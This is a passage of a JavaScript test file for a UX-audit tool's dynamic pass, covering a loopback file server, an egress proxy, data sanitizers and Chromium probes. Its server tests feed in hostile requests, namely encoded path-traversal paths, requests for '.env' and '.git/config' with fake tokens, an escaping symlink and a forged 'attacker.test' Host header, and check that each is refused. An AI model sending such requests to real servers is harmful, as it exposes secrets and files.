/**
 * runtime-ux-audit dynamic pass: pure helpers and the loopback server run
 * everywhere; the probes run in real Chromium and skip cleanly without it.
 */
import dgram from 'node:dgram';
import { mkdirSync, readFileSync, readdirSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import http from 'node:http';
import net from 'node:net';
import { join } from 'node:path';
import { pathToFileURL } from 'node:url';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { Ajv2020, addFormats, pluginRequire } from '../helpers/plugin-deps.mjs';
import {
  FIXED_TS, FIXTURES_DIR, REPO_ROOT, SKILL_DIR, chromiumAvailable, contextFor, runRule, tempDir, withServer, writeFiles,
} from './helpers.mjs';
import { RULES, auditRuntimeUx } from '../../plugins/atelier/skills/runtime-ux-audit/index.mjs';
import { emptyFacts, runDynamicPass } from '../../plugins/atelier/skills/runtime-ux-audit/dynamic/index.mjs';
import { summarizeInteractions } from '../../plugins/atelier/skills/runtime-ux-audit/dynamic/inp.mjs';
import { contentTypeFor, hasHiddenSegment, startServer } from '../../plugins/atelier/skills/runtime-ux-audit/dynamic/serve.mjs';
import {
  LAUNCH_OPTIONS, cleanEntries, cleanLoaf, cleanReflow, cleanSweep, cleanTextSpacing, errorMessage, freshLoad, probeReflow, probeTextSpacing,
} from '../../plugins/atelier/skills/runtime-ux-audit/dynamic/probes.mjs';
import { launchUxChromium } from '../../plugins/atelier/skills/runtime-ux-audit/lib/browser.mjs';
import { UxAuditError } from '../../plugins/atelier/skills/runtime-ux-audit/lib/errors.mjs';
import { buildHtmlModel } from '../../plugins/atelier/skills/runtime-ux-audit/lib/html-model.mjs';
import { normalizeText } from '../../plugins/atelier/skills/runtime-ux-audit/lib/collect.mjs';
import { createPageUrls, safeRealpath } from '../../plugins/atelier/skills/runtime-ux-audit/lib/url.mjs';

const DYNAMIC_FIXTURES = join(FIXTURES_DIR, 'dynamic');
const DYNAMIC_DIR = join(SKILL_DIR, 'dynamic');

const ev = (interactionId, name, startTime, duration, processingStart = startTime, processingEnd = startTime, target = null) => ({
  interactionId, name, target, startTime, duration, processingStart, processingEnd,
});

describe('summarizeInteractions', () => {
  it('groups by interactionId and takes the longest entry as the latency', () => {
    const inp = summarizeInteractions([
      ev(1, 'pointerdown', 100, 24, 104, 110, 'button.a'),
      ev(1, 'click', 100, 96, 110, 180, 'button.a'),
      ev(2, 'keydown', 300, 40, 302, 330, '#b'),
      ev(0, 'mousemove', 400, 500),
    ], 2);
    expect(inp).toEqual({
      estimateMs: 96,
      p75InteractionMs: 96,
      maxMs: 96,
      count: 2,
      belowThreshold: false,
      worst: { name: 'click', target: 'button.a', inputDelayMs: 10, processingMs: 70, presentationMs: 16 },
    });
    // With what data-atelier-ignore says there.
    const marked = { ...ev(3, 'click', 500, 200, 500, 700, '#c'), ignore: ['inp-estimate-over-budget'] };
    expect(summarizeInteractions([ev(1, 'click', 100, 96), marked]).worst).toMatchObject({ target: '#c', ignore: marked.ignore });
  });

  it('skips one outlier per 50 interactions (interactionCount 120 picks index 2)', () => {
    const entries = [];
    for (let i = 1; i <= 10; i++) entries.push(ev(i, 'click', i * 1000, i * 10));
    const inp = summarizeInteractions(entries, 120);
    expect(inp.maxMs).toBe(100);
    expect(inp.estimateMs).toBe(80);
    // Without a count the group count (10) is used: floor(10 / 50) = 0.
    expect(summarizeInteractions(entries, null).estimateMs).toBe(100);
    // The index never runs past the last group.
    expect(summarizeInteractions(entries.slice(0, 2), 5000).estimateMs).toBe(10);
  });

  it('uses the nearest-rank p75', () => {
    const entries = [10, 20, 30, 40].map((d, i) => ev(i + 1, 'click', i * 100, d));
    expect(summarizeInteractions(entries).p75InteractionMs).toBe(30);
    expect(summarizeInteractions(entries.slice(0, 1)).p75InteractionMs).toBe(10);
    const five = [16, 24, 32, 48, 200].map((d, i) => ev(i + 1, 'click', i * 100, d));
    expect(summarizeInteractions(five).p75InteractionMs).toBe(48);
  });

  it('returns nulls for no entries, with belowThreshold only when interactions happened', () => {
    const empty = { estimateMs: null, p75InteractionMs: null, maxMs: null, count: 0, worst: null };
    expect(summarizeInteractions([])).toEqual({ ...empty, belowThreshold: false });
    expect(summarizeInteractions(undefined, null, { attempted: 0 })).toEqual({ ...empty, belowThreshold: false });
    expect(summarizeInteractions([], null, { attempted: 3 })).toEqual({ ...empty, belowThreshold: true });
    expect(summarizeInteractions([], 4)).toEqual({ ...empty, belowThreshold: true });
  });

  it('ignores malformed entries, breaks ties by id and rounds to integers', () => {
    const inp = summarizeInteractions([
      null, 'x', { interactionId: 'a', duration: 10 }, { interactionId: 5, duration: Number.NaN },
      ev(9, 'click', 10.4, 40.4, 12.2, 30.7, '#late'),
      ev(3, 'keydown', 0.2, 40.4, 1.1, 20.6, '#early'),
    ]);
    expect(inp.count).toBe(2);
    expect(inp.worst.target).toBe('#early');
    expect(inp.estimateMs).toBe(40);
    for (const v of Object.values(inp.worst)) if (typeof v === 'number') expect(Number.isInteger(v)).toBe(true);
  });

  it('never reports negative sub-parts', () => {
    // Event Timing rounds duration to 8 ms, so start + duration can land before processingEnd.
    const inp = summarizeInteractions([ev(1, 'click', 100, 16, 90, 120)]);
    expect(inp.worst).toMatchObject({ inputDelayMs: 0, processingMs: 30, presentationMs: 0 });
    const partial = summarizeInteractions([{ interactionId: 2, name: 'tap', duration: 20, startTime: 5 }]);
    expect(partial.worst).toMatchObject({ name: 'tap', target: null, inputDelayMs: 0, processingMs: 0, presentationMs: 0 });
  });
});

/** Send a raw HTTP/1.1 request so the path reaches the server unnormalized. */
function rawRequest(port, path, { method = 'GET', host = `127.0.0.1:${port}` } = {}) {
  return new Promise((resolve, reject) => {
    const sock = net.connect(port, '127.0.0.1', () => {
      sock.write(`${method} ${path} HTTP/1.1\r\nHost: ${host}\r\nConnection: close\r\n\r\n`);
    });
    let data = '';
    sock.setEncoding('latin1');
    sock.on('data', (d) => { data += d; });
    sock.on('end', () => {
      const [head, ...rest] = data.split('\r\n\r\n');
      resolve({ status: Number(head.split(' ')[1]), head: head.toLowerCase(), body: rest.join('\r\n\r\n') });
    });
    sock.on('error', reject);
  });
}

describe('loopback server (serve.mjs)', () => {
  let tmp;
  let server;
  let linked = false;

  beforeAll(async () => {
    tmp = tempDir('ux-serve-');
    const site = join(tmp.dir, 'site');
    writeFiles(site, {
      'index.html': '<!doctype html><p>hi</p>',
      'css/site.css': 'p{color:red}',
      'js/app.mjs': 'export const x = 1;',
      'dir with space/caf\u00e9.js': 'var y = 2;',
      'data.bin': Buffer.from([1, 2, 3]),
      'sub/index.html': '<p>sub</p>',
      '.env': 'TOKEN=secret-env',
      '.git/config': 'url = https://token@example.com/repo.git',
      '.well-known/x.json': '{"ok":true}',
      'sub/.hidden/y.txt': 'hidden',
    });
    writeFileSync(join(tmp.dir, 'secret.txt'), 'top secret');
    mkdirSync(join(tmp.dir, 'outside'));
    writeFileSync(join(tmp.dir, 'outside', 'leak.txt'), 'leaked');
    try {
      symlinkSync(join(tmp.dir, 'outside'), join(site, 'link'), 'junction');
      // A plainly named link into a dot folder.
      symlinkSync(join(site, '.git'), join(site, 'gitlink'), 'junction');
      linked = true;
    } catch {
      linked = false;
    }
    server = await startServer(site);
  });

  afterAll(async () => {
    await server?.close();
    tmp?.cleanup();
  });

  it('serves files with a content type and no cache headers', async () => {
    const res = await fetch(`${server.origin}/css/site.css`);
    expect(res.status).toBe(200);
    expect(res.headers.get('content-type')).toBe('text/css; charset=utf-8');
    expect(res.headers.get('cache-control')).toBeNull();
    expect(await res.text()).toBe('p{color:red}');
    const mod = await fetch(`${server.origin}/js/app.mjs?v=2#x`);
    expect(mod.headers.get('content-type')).toBe('text/javascript; charset=utf-8');
    const bin = await fetch(`${server.origin}/data.bin`);
    expect(bin.headers.get('content-type')).toBe('application/octet-stream');
    expect(Buffer.from(await bin.arrayBuffer())).toEqual(Buffer.from([1, 2, 3]));
  });

  it('answers HEAD with headers only and refuses other methods', async () => {
    const head = await rawRequest(server.port, '/index.html', { method: 'HEAD' });
    expect(head.status).toBe(200);
    expect(head.head).toContain('content-length: 24');
    expect(head.body).toBe('');
    const post = await rawRequest(server.port, '/index.html', { method: 'POST' });
    expect(post.status).toBe(405);
    expect(post.head).toContain('allow: get, head');
  });

  it('returns 404 for missing files and directories (no listing)', async () => {
    expect((await fetch(`${server.origin}/nope.html`)).status).toBe(404);
    expect((await fetch(`${server.origin}/`)).status).toBe(404);
    expect((await fetch(`${server.origin}/sub/`)).status).toBe(404);
    expect((await fetch(`${server.origin}/sub/index.html`)).status).toBe(200);
  });

  it('never serves anything outside the root', async () => {
    for (const path of ['/../secret.txt', '/..%2fsecret.txt', '/..%2F..%2Fsecret.txt', '/..%5csecret.txt', '/%2e%2e/secret.txt', '/css/..%2f..%2fsecret.txt']) {
      const res = await rawRequest(server.port, path);
      expect(res.status, path).toBe(404);
      expect(res.body, path).not.toContain('top secret');
    }
    expect((await rawRequest(server.port, '/index.html%00.txt')).status).toBe(400);
    expect((await rawRequest(server.port, '/%E0%A4%A')).status).toBe(400);
  });

  it('refuses a link that escapes the root', async (ctx) => {
    // A directory junction on Windows, a directory symlink elsewhere.
    if (!linked) ctx.skip();
    const res = await rawRequest(server.port, '/link/leak.txt');
    expect(res.status).toBe(404);
    expect(res.body).not.toContain('leaked');
  });

  it('never serves dot-named files or folders, except .well-known', async () => {
    for (const path of ['/.env', '/%2eenv', '/.git/config', '/%2Egit/config', '/sub/.hidden/y.txt', '/sub/..%2f.env', '/sub%5C..%5C.env', '/a%5C.env']) {
      const res = await rawRequest(server.port, path);
      expect(res.status, path).toBe(404);
      expect(res.body, path).not.toMatch(/secret-env|token@|hidden/);
    }
    const ok = await fetch(`${server.origin}/.well-known/x.json`);
    expect(ok.status).toBe(200);
    expect(await ok.json()).toEqual({ ok: true });
    expect(hasHiddenSegment('a/.env')).toBe(true);
    expect(hasHiddenSegment('a\\.git\\config')).toBe(true);
    expect(hasHiddenSegment('.well-known/x')).toBe(false);
    expect(hasHiddenSegment('css/site.css')).toBe(false);
  });

  it('refuses a plainly named link into a dot folder', async (ctx) => {
    if (!linked) ctx.skip();
    const res = await rawRequest(server.port, '/gitlink/config');
    expect(res.status).toBe(404);
    expect(res.body).not.toContain('token@');
  });

  it('only answers requests addressed to its own host', async () => {
    const res = await rawRequest(server.port, '/index.html', { host: 'attacker.test' });
    expect(res.status).toBe(403);
    const status = await new Promise((resolve, reject) => {
      http.get({ host: '127.0.0.1', port: server.port, path: '/index.html', headers: { host: `localhost:${server.port}` } }, (r) => {
        r.resume();
        resolve(r.statusCode);
      }).on('error', reject);
    });
    expect(status).toBe(403);
  });

  it('maps files to served URLs and back', async () => {
    const file = join(server.root, 'dir with space', 'caf\u00e9.js');
    const url = server.urlFor(file);
    expect(url).toBe(`${server.origin}/dir%20with%20space/caf%C3%A9.js`);
    expect(await (await fetch(url)).text()).toBe('var y = 2;');
    expect(server.toFileUrl(`${url}?v=1#top`)).toBe(pathToFileURL(file).href);
    expect(server.toFileUrl('https://example.com/x.js')).toBeNull();
    expect(server.toFileUrl('not a url')).toBeNull();
    expect(server.toFileUrl(`${server.origin}/%E0%A4%A`)).toBeNull();
    expect(server.toFileUrl(`${server.origin}/..%2fsecret.txt`)).toBeNull();
  });

  it('knows common content types and rejects a missing root', async () => {
    expect(contentTypeFor('a.HTML')).toBe('text/html; charset=utf-8');
    expect(contentTypeFor('x.webmanifest')).toBe('application/manifest+json; charset=utf-8');
    expect(contentTypeFor('font.woff2')).toBe('font/woff2');
    expect(contentTypeFor('noext')).toBe('application/octet-stream');
    await expect(startServer(join(tmp.dir, 'missing-root'))).rejects.toThrow(/Root directory not found/);
  });
});

describe('fact sanitizers', () => {
  it('cleanSweep keeps the contract shape and drops hostile values', () => {
    const long = 'x'.repeat(5000);
    const out = cleanSweep({
      interactive: [
        { selector: '#a', tag: 'button', role: null, type: 'submit', text: 'Buy now', rect: { x: 1.234, y: 2, width: 11.999, height: 12 }, visible: true, disabled: false, inlineInText: false },
        { selector: long, tag: 7, role: 'button', type: {}, text: long, rect: null, visible: 'yes', disabled: 1, inlineInText: true },
        'junk',
        { selector: '#c' },
      ],
      interactiveTruncated: false,
      repeatedGroups: [{ parentSelector: '#feed', signature: 'li.item', count: 40.4, belowFoldCount: -3, contentVisibility: 'auto' }, null],
      viewTransitionNames: [{ name: 'hero', selectors: ['a', 'b', 3, 'c', 'd', 'e', 'f'] }],
    }, 2);
    expect(out.interactive).toHaveLength(2);
    expect(out.interactive[0]).toEqual({ selector: '#a', tag: 'button', role: null, type: 'submit', text: 'Buy now', rect: { x: 1.23, y: 2, width: 12, height: 12 }, visible: true, disabled: false, inlineInText: false });
    expect(out.interactive[1]).toMatchObject({ tag: '', role: 'button', type: null, rect: { x: 0, y: 0, width: 0, height: 0 }, visible: false, disabled: false, inlineInText: true });
    expect(out.interactive[1].selector.length).toBe(1000);
    expect(out.interactive[1].text.length).toBe(60);
    expect(out.interactiveTruncated).toBe(true);
    expect(out.repeatedGroups).toEqual([{ parentSelector: '#feed', signature: 'li.item', count: 40, belowFoldCount: 0, contentVisibility: false }]);
    expect(out.viewTransitionNames).toEqual([{ name: 'hero', selectors: ['a', 'b', 'c', 'd', 'e'] }]);
    expect(cleanSweep({}, 10)).toEqual({ interactive: [], interactiveTruncated: false, repeatedGroups: [], viewTransitionNames: [] });
    expect(() => cleanSweep(null)).toThrow(/no data/);
  });

  it('cleanReflow and cleanTextSpacing keep the contract shape and drop hostile values', () => {
    const long = 'x'.repeat(5000);
    const offender = { selector: '#box', tag: 'div', width: 600.4, past: 279.6, text: false, exempt: false };
    const reflow = cleanReflow({ clientWidth: 320, scrollWidth: 600.2, vertical: 'yes', clipped: 1, offenders: [offender, null, { selector: long, tag: {}, width: -4, past: Number.NaN, text: 1, exempt: true }] });
    expect(reflow).toEqual({
      viewport: { width: 320, height: 256 }, clientWidth: 320, scrollWidth: 600, vertical: false, clipped: false,
      offenders: [
        { selector: '#box', tag: 'div', widthPx: 600, pastPx: 280, text: false, exempt: false },
        { selector: long.slice(0, 1000), tag: '', widthPx: 0, pastPx: 0, text: false, exempt: true },
      ],
    });
    expect(cleanReflow({ offenders: Array(300).fill(offender) }).offenders).toHaveLength(200);
    expect(cleanReflow({ clientWidth: '320', offenders: 'x' })).toMatchObject({ clientWidth: 0, scrollWidth: 0, offenders: [] });

    const box = { selector: '#total', tag: 'p', text: 'Total due', cut: 24.6, shortened: false, cutBefore: true };
    expect(cleanTextSpacing({ clipped: [box, 7, { text: long, cut: Infinity, shortened: 'yes' }] })).toEqual({
      clipped: [
        { selector: '#total', tag: 'p', text: 'Total due', cutPx: 25, shortened: false, cutBefore: true },
        { selector: '', tag: '', text: long.slice(0, 60), cutPx: 0, shortened: false, cutBefore: false },
      ],
    });
    expect(cleanTextSpacing({ clipped: Array(300).fill(box) }).clipped).toHaveLength(200);
    expect(cleanTextSpacing({})).toEqual({ clipped: [] });
    for (const clean of [cleanReflow, cleanTextSpacing]) expect(() => clean(null)).toThrow(/no data/);
  });

  it('cleanEntries validates numbers and caps the list', () => {
    const out = cleanEntries([
      ev(1, 'click', 10.5, 40, 12, 30, '#a'),
      { interactionId: 0, startTime: 1, duration: 20 },
      { interactionId: 2, startTime: 'x', duration: 20 },
      { interactionId: 3, startTime: 1, duration: 20, name: 5, target: 9 },
      [],
    ]);
    expect(out).toEqual([
      ev(1, 'click', 10.5, 40, 12, 30, '#a'),
      { interactionId: 3, name: '', target: null, startTime: 1, duration: 20, processingStart: 1, processingEnd: 1 },
    ]);
    expect(cleanEntries(Array.from({ length: 10 }, (_, i) => ev(i + 1, 'click', i, 20)), 4)).toHaveLength(4);
    expect(cleanEntries('nope')).toEqual([]);
  });

  it('keep the data-atelier-ignore values of an element, and leave them out when there are none', () => {
    const long = 'x'.repeat(5000);
    const raw = { ignore: ['tap-target-under-minimum', '', 7, null, long] };
    const sweep = cleanSweep({ interactive: [raw], repeatedGroups: [raw], viewTransitionNames: [raw] });
    for (const fact of [
      sweep.interactive[0], sweep.repeatedGroups[0], sweep.viewTransitionNames[0], cleanReflow({ offenders: [raw] }).offenders[0],
      cleanTextSpacing({ clipped: [raw] }).clipped[0], cleanEntries([{ ...ev(1, 'click', 10, 40), ...raw }])[0],
    ]) expect(fact.ignore).toEqual(['tap-target-under-minimum', '', long.slice(0, 1000)]);
    expect(cleanReflow({ offenders: [{ ignore: Array(50).fill('') }] }).offenders[0].ignore).toHaveLength(20);
    for (const ignore of [[], [7], 'all', null, undefined]) expect(cleanReflow({ offenders: [{ ignore }] }).offenders[0]).not.toHaveProperty('ignore');
  });

  it('cleanLoaf maps script URLs to display strings and rounds', () => {
    const display = (u) => u.replace('http://127.0.0.1:9/', '');
    const scrub = (s) => s.split('http://127.0.0.1:9/').join('');
    const out = cleanLoaf([
      {
        startTime: 1200.6, duration: 180.2, blockingDuration: 130.4,
        scripts: [
          { invoker: 'BUTTON#buy.onclick', invokerType: 'event-listener', sourceURL: 'http://127.0.0.1:9/js/slow.js', sourceFunctionName: 'onBuy', sourceCharPosition: 73, duration: 152.4, forcedStyleAndLayoutDuration: 0 },
          { invoker: 'http://127.0.0.1:9/js/boot.js', invokerType: 'classic-script', sourceURL: '', duration: 101 },
          { invoker: 'Promise.then at http://127.0.0.1:9/js/a.js', sourceURL: null },
        ],
      },
      { startTime: 'bad' },
      7,
    ], display, scrub);
    expect(out).toEqual([{
      startTime: 1201, durationMs: 180, blockingDurationMs: 130,
      scripts: [
        { invoker: 'BUTTON#buy.onclick', invokerType: 'event-listener', sourceURL: 'js/slow.js', sourceFunctionName: 'onBuy', sourceCharPosition: 73, durationMs: 152, forcedStyleAndLayoutDurationMs: 0 },
        { invoker: 'js/boot.js', invokerType: 'classic-script', sourceURL: '', sourceFunctionName: '', sourceCharPosition: -1, durationMs: 101, forcedStyleAndLayoutDurationMs: 0 },
        { invoker: 'Promise.then at js/a.js', invokerType: '', sourceURL: '', sourceFunctionName: '', sourceCharPosition: -1, durationMs: 0, forcedStyleAndLayoutDurationMs: 0 },
      ],
    }]);
  });

  it('errorMessage keeps one clean line', () => {
    expect(errorMessage(new Error('page.goto: net::ERR_FAILED at http://127.0.0.1:9/index.html\nCall log:\n  - navigating'), (s) => s.split('http://127.0.0.1:9/').join('')))
      .toBe('page.goto: net::ERR_FAILED at index.html');
    expect(errorMessage('\u001b[2mdim\u001b[22m   text')).toBe('dim text');
    expect(errorMessage(new Error(''))).toBe('unknown error');
    expect(errorMessage(`${'y'.repeat(400)}`)).toHaveLength(300);
  });
});

describe('runDynamicPass without a browser', () => {
  it('returns all-null facts from emptyFacts()', () => {
    expect(emptyFacts()).toEqual({ engine: null, profile: null, navigation: null, rendered: null, sweep: null, interactions: null, dialogs: null, bfcache: null, reflow: null, textSpacing: null, errors: [] });
  });

  it('rejects inputs it cannot load', async () => {
    await expect(runDynamicPass({ page: { kind: 'http', url: 'ftp://x.test/' } })).rejects.toThrow(TypeError);
    await expect(runDynamicPass({ page: { kind: 'file', url: 'file:///x.html', filePath: null, root: null } })).rejects.toThrow(/filePath and page.root/);
  });

  it('passes a launch failure through (the friendly Chromium error)', async () => {
    const { dir, cleanup } = tempDir('ux-dyn-');
    try {
      writeFiles(dir, { 'index.html': '<p>x</p>' });
      const root = safeRealpath(dir);
      const missing = new UxAuditError('CHROMIUM_MISSING', "runtime-ux-audit --dynamic needs Playwright's Chromium.", { hint: 'npx playwright install chromium' });
      let seen = null;
      const launch = async (opts) => {
        seen = opts;
        throw missing;
      };
      await expect(runDynamicPass({ page: { kind: 'file', url: '', filePath: join(root, 'index.html'), root }, launch })).rejects.toBe(missing);
      // A local input launches behind the egress proxy, with no WebRTC UDP and no DNS in Chromium.
      expect(seen).toEqual({
        channel: 'chromium',
        ignoreDefaultArgs: ['--disable-back-forward-cache'],
        proxy: { server: expect.stringMatching(/^http:\/\/127\.0\.0\.1:\d+$/), bypass: '<-loopback>' },
        args: ['--webrtc-ip-handling-policy=disable_non_proxied_udp', '--host-resolver-rules=MAP * ~NOTFOUND , EXCLUDE 127.0.0.1'],
      });
      await expect(runDynamicPass({ page: { kind: 'http', url: 'http://127.0.0.1:9/' }, launch })).rejects.toBe(missing);
      expect(seen).toEqual({ channel: 'chromium', ignoreDefaultArgs: ['--disable-back-forward-cache'] });
      expect(LAUNCH_OPTIONS.channel).toBe('chromium');
    } finally {
      cleanup();
    }
  });

  it('starts a deny-by-default proxy for a local input and closes it with the pass', async () => {
    const { dir, cleanup } = tempDir('ux-dyn-proxy-');
    try {
      writeFiles(dir, { 'index.html': '<p>x</p>' });
      const root = safeRealpath(dir);
      const page = { kind: 'file', url: '', filePath: join(root, 'index.html'), root };
      const hits = [];
      await withServer((req, res) => {
        hits.push(`${req.method} ${req.url}`);
        res.writeHead(200, { 'Content-Type': 'text/plain', 'Content-Length': 13, 'X-Upstream': 'yes' });
        res.end('upstream body');
      }, async (other) => {
        const { host } = new URL(other);
        const stop = new Error('stop');
        let proxyPort = 0;
        // The launch hook runs while the proxy is up: talk to it the way Chromium would, then end the pass.
        const through = async (allowOrigins) => {
          const seen = {};
          const launch = async (opts) => {
            proxyPort = Number(new URL(opts.proxy.server).port);
            seen.get = await rawRequest(proxyPort, `${other}/file?q=1`, { host });
            seen.originForm = await rawRequest(proxyPort, '/index.html', { host });
            seen.tunnel = await new Promise((resolve, reject) => {
              const sock = net.connect(proxyPort, '127.0.0.1', () => sock.write(`CONNECT ${host} HTTP/1.1\r\nHost: ${host}\r\n\r\n`));
              let data = '';
              let sent = false;
              sock.setEncoding('latin1');
              sock.on('data', (d) => {
                data += d;
                if (!sent && data.startsWith('HTTP/1.1 200') && data.includes('\r\n\r\n')) {
                  sent = true;
                  sock.write(`GET /tunnel HTTP/1.1\r\nHost: ${host}\r\nConnection: close\r\n\r\n`);
                }
              });
              sock.on('end', () => resolve(data));
              sock.on('error', reject);
            });
            throw stop;
          };
          await expect(runDynamicPass({ page, launch, allowOrigins })).rejects.toBe(stop);
          return seen;
        };

        const denied = await through([]);
        expect(denied.get.status).toBe(403);
        expect(denied.originForm.status).toBe(403);
        expect(denied.tunnel).toMatch(/^HTTP\/1\.1 403 /);
        expect(hits).toEqual([]);
        await expect(new Promise((resolve, reject) => {
          net.connect(proxyPort, '127.0.0.1').once('connect', resolve).once('error', reject);
        })).rejects.toThrow();

        const allowed = await through([other]);
        expect(allowed.get.status).toBe(200);
        expect(allowed.get.head).toContain('x-upstream: yes');
        expect(allowed.get.body).toBe('upstream body');
        // Still a proxy only: a request that names no allowed origin is refused.
        expect(allowed.originForm.status).toBe(403);
        expect(allowed.tunnel).toMatch(/^HTTP\/1\.1 200 /);
        expect(allowed.tunnel).toContain('upstream body');
        expect(hits).toEqual(['GET /file?q=1', 'GET /tunnel']);
      });
    } finally {
      cleanup();
    }
  });

  it('closes the browser when setup fails', async () => {
    let closed = 0;
    const browser = {
      version: () => '0',
      newContext: async () => { throw new Error('context refused'); },
      close: async () => { closed++; },
    };
    await expect(runDynamicPass({ page: { kind: 'http', url: 'http://127.0.0.1:9/' }, launch: async () => browser })).rejects.toThrow('context refused');
    expect(closed).toBe(1);
  });

  it('resolves with a timeout error when the deadline beats the launch, and still closes the browser', async () => {
    let closed = 0;
    const browser = {
      version: () => '0',
      newContext: async () => { throw new Error('closed'); },
      close: async () => { closed++; },
    };
    const launch = () => new Promise((resolve) => { setTimeout(() => resolve(browser), 150); });
    const facts = await runDynamicPass({ page: { kind: 'http', url: 'http://127.0.0.1:9/' }, launch, limits: { dynamicTimeoutMs: 10 } });
    expect(facts.engine).toBeNull();
    expect(facts.errors).toEqual([{ probe: 'timeout', message: 'the dynamic pass reached its 10 ms limit; the remaining probes did not run' }]);
    expect(closed).toBe(1);
  });
});

describe('freshLoad without a browser', () => {
  const url = 'http://127.0.0.1:9/app#/home';
  /** A page on url. Its loads end as the lists say: with an HTTP status or an error, and with what becomes of the blank page before them. */
  const fakePage = (outcomes, blanks = []) => {
    const log = [];
    let at = url;
    let blank;
    return {
      log,
      url: () => at,
      goto: async (to) => {
        log.push(to);
        if (to === 'about:blank') {
          blank = blanks.shift() ?? 'comes';
          if (blank === 'comes') at = to;
          if (blank === 'comes' || blank === 'goes again') return null;
          throw new Error(`page.goto: Navigation to "${to}" is interrupted by another navigation to "${url}"`);
        }
        at = to;
        const outcome = outcomes.shift();
        if (typeof outcome === 'string') throw new Error(outcome);
        return { status: () => outcome };
      },
      waitForURL: async (to) => {
        if (to !== 'about:blank') return;
        if (blank !== 'comes late') throw new Error('page.waitForURL: Timeout 500ms exceeded.');
        at = to;
      },
      evaluate: async () => {},
    };
  };
  const once = ['about:blank', url];

  it('leaves the document before it first, however often it takes, up to three times', async () => {
    for (const [tries, ...blanks] of [[1, 'comes'], [1, 'comes late'], [3, 'stays away', 'goes again', 'comes'], [3, 'stays away', 'stays away', 'stays away', 'comes']]) {
      const page = fakePage([200], blanks);
      await freshLoad(page, url);
      expect(page.log, blanks.join()).toEqual([...Array(tries).fill('about:blank'), url]);
    }
  });

  it('loads once more when the page itself went somewhere meanwhile, and after no other failure', async () => {
    for (const error of [
      `page.goto: net::ERR_ABORTED at ${url}`,
      `page.goto: Navigation to "${url}" is interrupted by another navigation to "${url}"`,
      'page.evaluate: Execution context was destroyed, most likely because of a navigation',
    ]) {
      const page = fakePage([error, 200]);
      await freshLoad(page, url);
      expect(page.log, error).toEqual([...once, ...once]);
      const always = fakePage([error, error, 200]);
      await expect(freshLoad(always, url)).rejects.toThrow(error);
      expect(always.log, error).toEqual([...once, ...once]);
    }
    for (const [outcome, message] of [
      [503, 'the page answered Chromium with HTTP 503'], [`page.goto: net::ERR_CONNECTION_REFUSED at ${url}`, 'REFUSED'], ['page.goto: Timeout 30000ms exceeded.', 'Timeout'],
    ]) {
      const page = fakePage([outcome, 200]);
      await expect(freshLoad(page, url)).rejects.toThrow(message);
      expect(page.log, message).toEqual(once);
    }
  });
});

describe('reflow probe without a browser', () => {
  /** A page whose overflow reads come from the list; the read after them is the measurement. */
  const fakePage = (overflows, measured) => {
    const log = { sizes: [], waits: [] };
    return {
      log,
      viewportSize: () => ({ width: 412, height: 839 }),
      setViewportSize: async ({ width, height }) => { log.sizes.push([width, height]); },
      waitForTimeout: async (ms) => { log.waits.push(ms); },
      evaluate: async () => (overflows.length > 0 ? overflows.shift() : measured()),
    };
  };
  const sizes = [[320, 256], [412, 839]];

  it('measures once the page fits and has stopped changing', async () => {
    const page = fakePage([92, 0, 0], () => ({ clientWidth: 320, scrollWidth: 320 }));
    expect(await probeReflow(page)).toMatchObject({ clientWidth: 320, scrollWidth: 320 });
    expect(page.log).toEqual({ sizes, waits: [100, 100] });
  });

  it('gives a page that is too wide one second, as its scripts may answer the resize late', async () => {
    const page = fakePage(Array(11).fill(280), () => ({ clientWidth: 320, scrollWidth: 600 }));
    expect(await probeReflow(page)).toMatchObject({ clientWidth: 320, scrollWidth: 600 });
    expect(page.log).toEqual({ sizes, waits: Array(10).fill(100) });
  });

  it('puts the viewport back when the measurement fails', async () => {
    const page = fakePage([0, 0], () => { throw new Error('the page went away'); });
    await expect(probeReflow(page)).rejects.toThrow('the page went away');
    expect(page.log.sizes).toEqual(sizes);
  });
});

describe('browser init scripts', () => {
  const files = readdirSync(join(DYNAMIC_DIR, 'browser')).filter((f) => f.endsWith('.js'));

  it('never register unload, beforeunload or pagehide handlers (they would skew the bfcache probe)', () => {
    expect(files.sort()).toEqual(['layout.js', 'observers.js', 'sweep.js']);
    for (const f of files) {
      const src = readFileSync(join(DYNAMIC_DIR, 'browser', f), 'utf8');
      expect(src, f).not.toMatch(/addEventListener\(\s*['"`](unload|beforeunload|pagehide)/);
      expect(src, f).not.toMatch(/\bon(unload|beforeunload|pagehide)\s*=/);
    }
  });
});

// ---- real Chromium ----

function fileInput(rel) {
  const root = safeRealpath(DYNAMIC_FIXTURES);
  const filePath = join(root, rel);
  const docUrl = pathToFileURL(filePath).href;
  const urls = createPageUrls({ kind: 'file', docUrl, root });
  return { page: { kind: 'file', url: docUrl, filePath, root }, toDisplay: (u) => urls.toDisplay(u) };
}

describe.skipIf(!chromiumAvailable)('dynamic pass in Chromium', () => {
  let facts;
  let model;

  beforeAll(async () => {
    facts = await runDynamicPass({ ...fileInput('index.html'), limits: { maxDialogTriggers: 3 } });
    if (typeof facts.rendered?.html === 'string') {
      model = buildHtmlModel(normalizeText(facts.rendered.html), { source: 'rendered', displayPath: '(rendered DOM)' });
    }
  }, 120_000);

  it('records engine, profile and navigation with display URLs', () => {
    expect(facts.errors).toEqual([]);
    expect(facts.engine).toMatchObject({ name: 'chromium', headless: 'new' });
    expect(facts.engine.version).toMatch(/^\d+\./);
    expect(facts.profile).toEqual({ device: 'Pixel 7', viewport: { width: 412, height: 839 }, deviceScaleFactor: 2.625, cpuThrottle: 4 });
    expect(facts.navigation).toEqual({ status: 200, finalUrl: 'index.html' });
  });

  it('captures the rendered DOM without the loopback origin', () => {
    expect(facts.rendered.html).toContain('id="feed"');
    expect(facts.rendered.html).not.toContain('127.0.0.1');
  });

  it('sweeps interactive targets with document rects', () => {
    const byId = Object.fromEntries(facts.sweep.interactive.map((t) => [t.selector, t]));
    expect(byId['#menu']).toMatchObject({ tag: 'button', type: 'submit', text: 'Menu', visible: true, disabled: false, inlineInText: false });
    expect(byId['#menu'].rect.width).toBeLessThan(24);
    expect(byId['#menu'].rect.height).toBeLessThan(24);
    expect(byId['#buy'].rect.width).toBeGreaterThan(24);
    const link = facts.sweep.interactive.find((t) => t.tag === 'a');
    expect(link).toMatchObject({ text: 'terms', visible: true, inlineInText: true });
    expect(byId['#custom-close']).toMatchObject({ visible: false });
    expect(facts.sweep.interactiveTruncated).toBe(false);
  });

